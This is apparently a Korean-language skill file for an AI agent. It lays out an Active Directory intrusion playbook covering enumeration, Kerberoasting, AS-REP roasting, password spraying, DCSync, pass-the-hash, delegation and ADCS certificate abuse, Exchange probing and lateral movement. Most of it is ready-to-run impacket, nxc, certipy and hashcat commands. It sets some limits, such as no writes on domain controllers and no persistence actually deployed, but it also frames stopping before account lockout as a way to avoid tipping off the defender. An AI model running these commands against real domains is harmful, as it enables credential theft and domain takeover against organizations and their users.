---
name: active-directory-attack
description: 대상에 Windows 도메인 환경이 있거나, 도메인 계정을 확보했거나, 내부망 SMB/WinRM에 도달 가능할 때 호출 — 도메인 열거, Kerberoast/AS-REP, 위임, ADCS, DCSync, BloodHound 경로와 Exchange 공격면.
tags:
  cwe: [CWE-522, CWE-269, CWE-287]
  attack: [T1558.003, T1558.004, T1003.006, T1484, T1550.002]
  class: [active-directory, kerberos, domain, windows]
---

# 도메인 침투 요약

## 전제 조건

- 도메인 계정 하나(저권한이라도 무방) 또는 장악한 호스트 한 대. DC 주소와 DNS를 확인합니다(`nltest /dsgetdc:domain`).
- 모든 hash/티켓은 **전문을 fact로 기록**합니다(출처 호스트, 서비스, 만료 시각 포함).

## 열거(저소음 우선)

- 자격 증명 없음: `nxc smb <dc>`(버전/도메인 정보), `nxc ldap <dc> -u '' -p ''`(익명);
- 자격 증명 있음: `nxc smb <dc> -u user -p pass --users --groups --shares`;
- 도메인 정보: `net user /domain`, `net group "Domain Admins" /domain`, `Get-ADUser -Filter *`;
- BloodHound: SharpHound로 수집(`-c All`) → Domain Admins까지의 최단 경로 분석;
- 공유 열거: `nxc smb <host> -u user -p pass --shares`, SYSVOL/NETLOGON의 GPP를 중점 확인.

## 자격 증명 공격

| 기법 | 명령 | 설명 |
|---|---|---|
| Kerberoast | `impacket-GetUserSPNs dom/user:pass -dc-ip dc -request` | SPN 계정의 TGS 확보 → `hashcat -m 13100` |
| AS-REP | `impacket-GetNPUsers dom/ -usersfile users.txt -no-pass -format hashcat` | 사전 인증이 필요 없는 계정 → `hashcat -m 18200` |
| 비밀번호 스프레이 | `nxc smb <dc> -u users.txt -p 'Spring2026!' --continue-on-success` | 잠금 정책을 먼저 확인하고 2-3회로 제한 |
| GPP | `gpp-decrypt <cpassword>` | SYSVOL 안의 Groups.xml |
| DCSync | `impacket-secretsdump dom/admin:pass@dc` | 디렉터리 복제 권한 필요 |
| PtH | `impacket-wmiexec -hashes :<ntlm> user@host` | 평문이 없을 때의 측면 이동 |

## 위임

- 비제약 위임: `impacket-findDelegation dom/user:pass -dc-ip dc`;
- 제약 위임 → S4U 활용(`impacket-getST -spn cifs/host -impersonate administrator`);
- RBCD: `msDS-AllowedToActOnBehalfOfOtherIdentity`를 기록한 뒤 S4U로 진행.

## ADCS(인증서 서비스)

- `certipy find -u user@dom -p pass -dc-ip dc -vulnerable`;
- ESC1: 템플릿이 요청자의 SAN 지정을 허용 + 클라이언트 인증 → 관리자 인증서 신청;
- ESC8: HTTP relay → `certipy relay`;
- 인증서 확보 후: `certipy auth -pfx admin.pfx`로 TGT 교환.

## Exchange / 메일

- `/autodiscover/autodiscover.xml`, `/owa/`, `/ecp/`, `/mapi/` 핑거프린트;
- ProxyLogon/ProxyShell 계열 취약점은 **버전+동작** 이중 검증만 하고, 익스플로잇 체인을 바로 실행하지 않습니다;
- 메일함 열거는 OWA/EWS의 인증 응답 차이를 이용합니다(잠금 주의).

## 측면 이동과 지속성(시연 수준)

- WinRM: `nxc winrm <host> -u user -p pass -x whoami`;
- SMB exec: `impacket-psexec/smbexec`;
- 지속성은 가능 여부만 fact로 설명하고(예약 작업/서비스 등록), **실제로 배포하지 않습니다**.

## 증거와 경계

- 각 경로마다 시작 호스트/계정 → 기법 → 최종 권한을 기록해 재검토 가능한 체인을 만듭니다;
- 도메인 컨트롤러에서는 **어떤 쓰기 작업도 하지 않습니다**. DCSync는 필요한 계정의 hash만 내보냅니다(최소 집합);
- 잠금이 발생하기 전에 멈추고(계정이 잠기면 상대가 눈치챕니다), 판단에 쓰도록 fact로 기록합니다.
